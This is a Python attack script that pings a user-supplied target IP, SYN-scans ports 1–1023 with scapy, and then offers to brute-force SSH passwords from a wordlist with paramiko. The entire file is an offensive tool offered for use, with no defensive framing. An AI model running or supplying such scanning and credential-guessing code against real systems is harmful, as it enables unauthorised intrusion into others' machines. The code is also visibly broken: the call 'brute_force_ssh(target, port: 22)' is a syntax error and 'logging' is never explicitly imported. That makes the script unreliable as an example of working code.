from scapy.all import*
import paramiko


logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')


REGISTERED_PORTS = range(1, 1024)

def get_target():
    target = input("Enter the target IP address: ").strip()
    if not target:
        raise ValueError("Target IP address cannot be empty.")
    return target

def is_target_available(target):
    logging.info(f"Checking availability of target {target}...")
    try:
        conf.verb = 0
        icmp_pkt = sr1(IP(dst=target)/ICMP(), timeout=3)
        return icmp_pkt is not None
    except Exception as e:
        logging.error(f"Exception occurred while checking target availability: {e}")
        return False

def scan_port(target, port):
    source_port = RandShort()
    conf.verb = 0
    syn_pkt = sr1(IP(dst=target)/TCP(sport=source_port, dport=port, flags="S"), timeout=0.5)
    if syn_pkt and syn_pkt.haslayer(TCP) and syn_pkt[TCP].flags == 0x12:
        sr(IP(dst=target)/TCP(sport=source_port, dport=port, flags="R"), timeout=2)
        return True
    return False

def port_scan(target):
    open_ports = []
    logging.info(f"Starting port scan on {target}...")
    for port in REGISTERED_PORTS:
        if scan_port(target, port):
            logging.info(f"Port {port} is open")
            open_ports.append(port)
    logging.info("Finished scanning.")
    return open_ports

def brute_force_ssh(target, port):
    try:
        with open("PasswordList.txt", "r") as pw_file:
            passwords = pw_file.read().splitlines()
    except FileNotFoundError:
        logging.error("PasswordList.txt not found.")
        return

    user = input("Enter the SSH username: ").strip()
    if not user:
        logging.error("Username cannot be empty.")
        return

    ssh_conn = paramiko.SSHClient()
    ssh_conn.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    for password in passwords:
        try:
            ssh_conn.connect(target, port=port, username=user, password=password, timeout=1)
            logging.info(f"Password found: {password}")
            ssh_conn.close()
            break
        except paramiko.AuthenticationException:
            logging.info(f"{password} failed.")
        except Exception as e:
            logging.error(f"Connection error: {e}")

def main():
    try:
        target = get_target()
        if is_target_available(target):
            open_ports = port_scan(target)
            if 22 in open_ports:
                response = input("Port 22 is open. Do you want to perform a brute-force attack on it? (y/n): ").lower()
                if response == 'y':
                    brute_force_ssh(target, port: 22)
        else:
            logging.warning(f"Target {target} is not available. Exiting.")
    except Exception as e:
        logging.error(f"An error occurred: {e}")

if __name__ == "__main__":
    main()

